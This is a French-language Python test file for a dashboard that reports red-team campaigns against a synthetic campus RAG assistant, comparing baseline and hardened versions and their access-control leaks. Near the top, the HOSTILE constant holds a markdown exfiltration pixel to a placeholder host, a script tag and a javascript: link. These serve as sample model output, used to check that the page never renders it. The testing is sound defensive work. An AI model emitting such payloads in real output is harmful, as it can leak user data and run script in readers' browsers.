"""Tableau de bord : mêmes chiffres que le manifeste, dernière campagne d'abord, sorties du modèle jamais interprétées."""
from __future__ import annotations

import contextlib
import importlib.util
import io
import json
import os
import sqlite3
import sys
import tempfile
import unittest
from pathlib import Path
from unittest import mock

ROOT = Path(__file__).resolve().parents[1]
for path in (ROOT, ROOT / "scripts", ROOT / "dashboard"):
    if str(path) not in sys.path:
        sys.path.insert(0, str(path))

import campaigns
import run_before_after_tests as bench
from src.campushelp_rag_target import answer
from verify_evidence import read_jsonl

HOSTILE = "![pixel](https://example.invalid/fuite?d=TEMOIN) <script>alert('TEMOIN')</script> [clic](javascript:alert)"


def hostile_answer(prompt: str, role: str = "student", version: str = "hardened") -> dict:
    """Cible déterministe dont deux tests tournent mal : une réponse hostile et un appel en panne."""
    if prompt == TESTS[0]["prompt"]:
        return {**answer(prompt, role, version), "response": HOSTILE}
    if prompt == TESTS[1]["prompt"]:
        raise RuntimeError("Endpoint HTTP 429")
    return answer(prompt, role=role, version=version)


TESTS = bench.load_tests()


def write_campaign(evidence: Path, stamp: str, ask=answer) -> None:
    """Joue une vraie campagne hors ligne dans ``evidence``."""
    con = sqlite3.connect(":memory:")
    con.executescript(bench.SCHEMA.read_text(encoding="utf-8"))
    with (
        mock.patch.dict(os.environ, {"REDTEAM_EVIDENCE_DIR": str(evidence)}),
        mock.patch.object(bench, "EVIDENCE", evidence),
        mock.patch.object(bench, "ensure_db", return_value=con),
        mock.patch.object(bench, "utc_stamp", return_value=stamp),
        mock.patch.object(bench, "answer", ask),
        mock.patch.object(sys, "argv", ["campagne"]),
        mock.patch("run_before_after_tests.time.sleep"),
        contextlib.redirect_stdout(io.StringIO()),
    ):
        bench.main()
    con.close()


class CampaignsTest(unittest.TestCase):
    def test_latest_local_campaign_comes_first_and_the_sample_last(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            evidence = Path(tmp)
            (evidence / "rag").mkdir()
            for name in (
                "baseline_20250101T000000Z", "hardened_20250101T000000Z",  # plus ancienne que l'exemple du kit
                "baseline_20270101T000000Z", "hardened_20270101T000000Z", "trace_20270101T000000Z", "reasoning_20270101T000000Z",
                "rag/campus_info_single_20260601T000000Z", "trace_20280101T000000Z",  # arrêtée avant son premier essai : rien à montrer
            ):
                (evidence / f"{name}.jsonl").touch()
            found = campaigns.find(evidence)
        self.assertEqual(
            [(c.stamp[:4], c.target, c.versions) for c in found],
            [("2027", "", ("baseline", "hardened")), ("2026", "campus_info", ("single",)), ("2025", "", ("baseline", "hardened")), ("2026", "", ("baseline", "hardened"))],
        )
        self.assertEqual(found[1].path("trace").name, "campus_info_trace_20260601T000000Z.jsonl")
        self.assertEqual([c.directory == campaigns.SAMPLE for c in found], [False, False, False, True])

    def test_figures_are_those_of_the_manifest_and_ignore_errors(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            evidence = Path(tmp)
            write_campaign(evidence, "20270101T000000Z", hostile_answer)
            manifest = json.loads((evidence / "manifest_20270101T000000Z.json").read_text(encoding="utf-8"))
            rows = {v: read_jsonl(evidence / f"{v}_20270101T000000Z.jsonl") for v in ("baseline", "hardened")}
            campaign = campaigns.find(evidence)[0]
            self.assertEqual(campaigns.check(campaign)[0], [])
            campaign.path("trace").unlink()
            self.assertTrue(campaigns.check(campaign)[0])
        for version in rows:
            f = campaigns.figures(rows[version])
            self.assertEqual((f["score"], f["high"], f["errors"]), tuple(manifest["results"][version][k] for k in ("weighted_score", "high_findings", "errors")))
            self.assertEqual(f["errors"], 1)
        passed = sum(r["pass_fail"] == "PASS" for r in rows["hardened"])
        self.assertAlmostEqual(campaigns.figures(rows["hardened"])["pass_rate"], passed / (len(TESTS) - 1))
        self.assertNotIn(TESTS[1]["test_id"], campaigns.figures(rows["baseline"])["high"])

    def test_campaign_with_errors_only_has_no_score(self) -> None:
        row = {"pass_fail": "ERROR", "test_id": "X", "severity": "High", "severity_weight": 3, "weighted_score_component": 0.0}
        f = campaigns.figures([row])
        self.assertEqual((f["score"], f["pass_rate"], f["errors"]), (None, None, 1))

    def test_unreadable_manifest_is_reported_not_raised(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            campaign = campaigns.Campaign(Path(tmp), "", "20270101T000000Z", ("baseline",))
            self.assertIsNone(campaigns.check(campaign))
            for content in ("{", "{}", '{"files": {"x": "y"}, "config": {}}'):
                campaign.path("manifest", ".json").write_text(content, encoding="utf-8")
                self.assertIn("illisibles", campaigns.check(campaign)[0][0])

    def test_chain_shows_both_versions_and_unreached_steps(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            write_campaign(Path(tmp), "20270101T000000Z")
            lines = read_jsonl(Path(tmp) / "trace_20270101T000000Z.jsonl")
        by_version = {line["target_version"]: line for line in lines if line["test_id"] == "RAG-ACL-001"}
        table = {step["contrôle"]: (step["baseline"], step["hardened"]) for step in campaigns.chain(by_version)}
        self.assertEqual(table["documents exclus par les droits"], ("—", "internal_synthetic_policy, internal_synthetic_assessment_rules"))
        self.assertEqual(table["marqueurs interdits envoyés au modèle"][1], "aucun")
        self.assertIn("INTERNAL-DEMO-CODE", table["marqueurs interdits envoyés au modèle"][0])
        self.assertEqual(table["marqueurs cités"], ("—", "—"))
        self.assertEqual(table["verdict"], ("FAIL", "PASS"))

    def test_worst_tests_come_first(self) -> None:
        def row(test_id: str, severity: str, verdict: str) -> dict:
            return {"test_id": test_id, "severity": severity, "category": "c", "pass_fail": verdict}

        table = campaigns.tests({"baseline": [row("OK", "High", "PASS"), row("LOW", "Low", "FAIL"), row("HIGH", "High", "PARTIAL"), row("PANNE", "High", "ERROR")]})
        self.assertEqual([t["test_id"] for t in table][:2], ["HIGH", "LOW"])
        self.assertEqual(table[0]["baseline"], "1/1")


@unittest.skipUnless(importlib.util.find_spec("streamlit"), "streamlit absent : pip install -r requirements.txt")
class PageTest(unittest.TestCase):
    def page(self, evidence: Path):
        from streamlit.testing.v1 import AppTest

        with mock.patch.object(bench, "EVIDENCE", evidence), mock.patch.dict(os.environ, {"REDTEAM_EVIDENCE_DIR": str(evidence)}):
            page = AppTest.from_file(str(ROOT / "dashboard" / "streamlit_dashboard.py"), default_timeout=60).run()
        self.assertFalse(page.exception, page.exception)
        return page

    def choose(self, page, test_id: str, evidence: Path):
        (test,) = [box for box in page.selectbox if box.label == "Test"]
        with mock.patch.object(bench, "EVIDENCE", evidence):
            page = test.select(test_id).run()
        self.assertFalse(page.exception, page.exception)
        return page

    def test_failed_call_has_a_chain_too(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            write_campaign(Path(tmp), "20270101T000000Z", hostile_answer)
            page = self.choose(self.page(Path(tmp)), TESTS[1]["test_id"], Path(tmp))
        (steps,) = [frame.value for frame in page.dataframe if "contrôle" in frame.value]
        self.assertEqual(list(steps[steps["contrôle"] == "verdict"]["hardened"]), ["ERROR"])

    def test_model_output_is_shown_raw_never_interpreted(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            write_campaign(Path(tmp), "20270101T000000Z", hostile_answer)
            page = self.choose(self.page(Path(tmp)), TESTS[0]["test_id"], Path(tmp))
        self.assertIn(HOSTILE, [block.value for block in page.code])
        for kind in ("markdown", "caption", "info", "error", "success", "subheader", "title"):
            for element in getattr(page, kind):
                self.assertNotIn("TEMOIN", element.value)

    def test_page_opens_on_the_latest_campaign_with_its_verification(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            write_campaign(Path(tmp), "20270101T000000Z", hostile_answer)
            page = self.page(Path(tmp))
            self.assertEqual(page.selectbox[0].value.stamp, "20270101T000000Z")
            self.assertEqual([box.value for box in page.success], ["Preuves vérifiées"])
            self.assertEqual([m.value for m in page.metric if m.label == "Essais en ERROR"], ["1", "1"])
            (Path(tmp) / "trace_20270101T000000Z.jsonl").unlink()
            self.assertEqual([box.value for box in self.page(Path(tmp)).error], ["Preuves non vérifiées"])

    def test_interrupted_campaign_can_still_be_read(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            write_campaign(Path(tmp), "20270101T000000Z", hostile_answer)
            complete = [(m.label, m.value) for m in self.page(Path(tmp)).metric]
            for path in Path(tmp).glob("*_20270101T000000Z.*"):
                if not path.name.startswith("trace_"):
                    path.unlink()
            page = self.page(Path(tmp))
        self.assertEqual([(m.label, m.value) for m in page.metric], complete)  # mêmes chiffres, tirés de la trace
        self.assertIn("non terminée", page.info[0].value)

    def test_sample_without_manifest_nor_trace_still_opens(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            page = self.page(Path(tmp))
        self.assertIn("exemple du kit", page.selectbox[0].value.label)


if __name__ == "__main__":
    unittest.main()
